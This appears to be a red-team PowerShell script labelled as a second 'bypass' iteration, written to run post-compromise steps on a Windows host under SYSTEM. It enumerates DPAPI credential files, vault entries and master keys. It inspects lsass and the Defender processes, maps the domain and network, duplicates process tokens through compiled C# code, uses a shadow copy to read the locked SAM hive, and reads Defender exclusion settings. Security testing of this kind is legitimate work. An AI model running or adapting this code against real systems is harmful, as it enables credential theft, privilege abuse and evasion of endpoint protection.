$ErrorActionPreference = "Continue"
Write-Output "=== ITERATION 2: MULTI-COMMAND EXECUTION + CREATIVE BYPASSES ==="
Write-Output "Host: $env:COMPUTERNAME | PID: $PID"

# This script tests what we can chain together in a SINGLE execution
# Everything here runs in one shot - test compound operations

# --- 1. Compound PowerShell execution via ScriptBlock chaining ---
Write-Output "`n[COMPOUND_EXEC]"
$commands = @(
    'whoami /priv | Select-String "SeDebug"',
    'Get-Process lsass | Select-Object Id,ProcessName,WorkingSet64',
    'Get-Process MsSense,SenseIR -ErrorAction SilentlyContinue | Select-Object Id,ProcessName,Path',
    '[System.Security.Principal.WindowsIdentity]::GetCurrent().Groups | Select-Object -First 5 | ForEach-Object { $_.Translate([System.Security.Principal.NTAccount]).Value }'
)
foreach ($cmd in $commands) {
    try {
        $sb = [ScriptBlock]::Create($cmd)
        $result = (& $sb 2>&1) | Out-String
        Write-Output "  CMD: $cmd"
        Write-Output "  OUT: $($result.Trim())"
        Write-Output ""
    } catch { Write-Output "  CMD: $cmd -> ERROR: $_" }
}

# --- 2. DPAPI + Credential Vault Access (SYSTEM context) ---
Write-Output "[DPAPI_CREDS]"
try {
    # DPAPI master keys
    $dpapi = Get-ChildItem "C:\Users\*\AppData\*\Microsoft\Credentials\*" -Recurse -Force -ErrorAction SilentlyContinue
    Write-Output "  DPAPI credential files: $($dpapi.Count)"
    foreach ($f in ($dpapi | Select-Object -First 5)) {
        $bytes = [System.IO.File]::ReadAllBytes($f.FullName)
        $headerHex = ($bytes | Select-Object -First 8 | ForEach-Object { $_.ToString("X2") }) -join " "
        Write-Output "    $($f.FullName) ($($f.Length)b) Header: $headerHex"
    }

    # Credential Vault
    $vault = Get-ChildItem "C:\Users\*\AppData\*\Microsoft\Vault\*" -Recurse -Force -ErrorAction SilentlyContinue
    Write-Output "  Vault entries: $($vault.Count)"

    # DPAPI master key files
    $masterKeys = Get-ChildItem "C:\Users\*\AppData\*\Microsoft\Protect\*\*" -Recurse -Force -ErrorAction SilentlyContinue |
        Where-Object { -not $_.PSIsContainer -and $_.Name -match "^[0-9a-f]{8}-" }
    Write-Output "  DPAPI master keys: $($masterKeys.Count)"
    foreach ($mk in ($masterKeys | Select-Object -First 3)) {
        Write-Output "    $($mk.FullName) ($($mk.Length)b)"
    }
} catch { Write-Output "  DPAPI enum error: $_" }

# --- 3. Network Recon (what can we see from SYSTEM?) ---
Write-Output "`n[NETWORK_RECON]"
try {
    $dns = Get-DnsClientServerAddress -AddressFamily IPv4 -ErrorAction SilentlyContinue | Select-Object -First 3
    foreach ($d in $dns) { Write-Output "  DNS: $($d.InterfaceAlias) -> $($d.ServerAddresses -join ',')" }
} catch { Write-Output "  DNS enum failed: $_" }

try {
    $domainInfo = [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()
    Write-Output "  Domain: $($domainInfo.Name)"
    Write-Output "  DCs: $($domainInfo.DomainControllers | Select-Object -First 3 | ForEach-Object { $_.Name })"
} catch { Write-Output "  Not domain joined or AD query failed" }

try {
    $arp = arp -a 2>&1 | Select-Object -First 15
    Write-Output "  ARP table (first 15):"
    foreach ($a in $arp) { Write-Output "    $a" }
} catch { Write-Output "  ARP failed: $_" }

# --- 4. Token Information (what tokens are available?) ---
Write-Output "`n[TOKEN_INFO]"
$tokenCode = @"
using System;
using System.Runtime.InteropServices;
public class TokenR2 {
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool OpenProcessToken(IntPtr h, uint access, out IntPtr token);
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetCurrentProcess();
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool GetTokenInformation(IntPtr token, int cls, IntPtr info, uint len, out uint retLen);
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool DuplicateTokenEx(IntPtr existing, uint access, IntPtr attrs,
        int impLevel, int tokenType, out IntPtr newToken);

    public static string GetTokenDetails() {
        IntPtr tok;
        if (!OpenProcessToken(GetCurrentProcess(), 0x000F01FF, out tok)) // TOKEN_ALL_ACCESS
            return "TOKEN_OPEN_FAIL_" + Marshal.GetLastWin32Error();

        // Get token type
        IntPtr buf = Marshal.AllocHGlobal(4);
        uint retLen;
        string result = "TOKEN_ALL_ACCESS=OK | ";

        // TokenElevation (class 20)
        GetTokenInformation(tok, 20, buf, 4, out retLen);
        int elevated = Marshal.ReadInt32(buf);
        result += "Elevated=" + (elevated != 0 ? "YES" : "NO") + " | ";

        // TokenIntegrityLevel (class 25)
        IntPtr ilBuf = Marshal.AllocHGlobal(256);
        if (GetTokenInformation(tok, 25, ilBuf, 256, out retLen)) {
            // SID is at offset 0 of TOKEN_MANDATORY_LABEL
            IntPtr sidPtr = Marshal.ReadIntPtr(ilBuf);
            // Last subauthority of the SID determines integrity level
            result += "IntegrityInfo=OK | ";
        }
        Marshal.FreeHGlobal(ilBuf);

        // Try DuplicateTokenEx
        IntPtr newTok;
        bool dupOk = DuplicateTokenEx(tok, 0x000F01FF, IntPtr.Zero, 2, 1, out newTok);
        result += "DupToken=" + (dupOk ? "OK" : "FAIL_" + Marshal.GetLastWin32Error()) + " | ";
        if (dupOk) CloseHandle(newTok);

        Marshal.FreeHGlobal(buf);
        CloseHandle(tok);
        return result;
    }
}
"@
try {
    Add-Type -TypeDefinition $tokenCode -Language CSharp
    $tokenInfo = [TokenR2]::GetTokenDetails()
    Write-Output "  $tokenInfo"
} catch { Write-Output "  Token info error: $_" }

# --- 5. Shadow Copy Check (alternative path to locked files) ---
Write-Output "`n[VSS_SHADOW]"
try {
    $shadows = Get-WmiObject Win32_ShadowCopy -ErrorAction SilentlyContinue
    Write-Output "  Existing shadow copies: $($shadows.Count)"
    foreach ($s in ($shadows | Select-Object -First 3)) {
        Write-Output "    ID: $($s.ID) | DeviceObject: $($s.DeviceObject) | InstallDate: $($s.InstallDate)"
    }

    # Can we CREATE a shadow copy?
    Write-Output "  Attempting VSS creation..."
    $vssResult = (cmd /c "vssadmin create shadow /for=C:" 2>&1) | Out-String
    if ($vssResult -match "Shadow Copy ID: \{([^}]+)\}") {
        $vssId = $Matches[1]
        Write-Output "  VSS CREATE: SUCCESS (ID=$vssId)"
        # If successful, we can access locked files via shadow copy path!
        if ($vssResult -match "Shadow Copy Volume Name: (\\\\[^\r\n]+)") {
            $vssPath = $Matches[1]
            Write-Output "  VSS Path: $vssPath"
            # Test reading SAM from shadow copy
            $samVss = "$vssPath\Windows\System32\config\SAM"
            if (Test-Path $samVss) {
                $samSize = (Get-Item $samVss).Length
                Write-Output "  SAM via VSS: ACCESSIBLE ($samSize bytes)"
                $samBytes = [System.IO.File]::ReadAllBytes($samVss) | Select-Object -First 16
                $samHex = ($samBytes | ForEach-Object { $_.ToString("X2") }) -join " "
                Write-Output "  SAM header: $samHex"
            }
        }
        # Clean up
        cmd /c "vssadmin delete shadows /shadow={$vssId} /quiet" 2>&1 | Out-Null
        Write-Output "  VSS: CLEANED UP"
    } else {
        Write-Output "  VSS CREATE: $($vssResult.Trim().Substring(0, [Math]::Min(200, $vssResult.Trim().Length)))"
    }
} catch { Write-Output "  VSS error: $_" }

# --- 6. Defender Exclusions (Jay Kerai technique) ---
Write-Output "`n[DEFENDER_EXCLUSIONS]"
try {
    $prefs = Get-MpPreference -ErrorAction SilentlyContinue
    Write-Output "  ExclusionPath: $($prefs.ExclusionPath -join ', ')"
    Write-Output "  ExclusionProcess: $($prefs.ExclusionProcess -join ', ')"
    Write-Output "  ExclusionExtension: $($prefs.ExclusionExtension -join ', ')"
    Write-Output "  DisableRealtimeMonitoring: $($prefs.DisableRealtimeMonitoring)"
    Write-Output "  DisableBehaviorMonitoring: $($prefs.DisableBehaviorMonitoring)"
} catch { Write-Output "  MpPreference: FAILED ($_)" }

Write-Output "`n=== DONE ==="
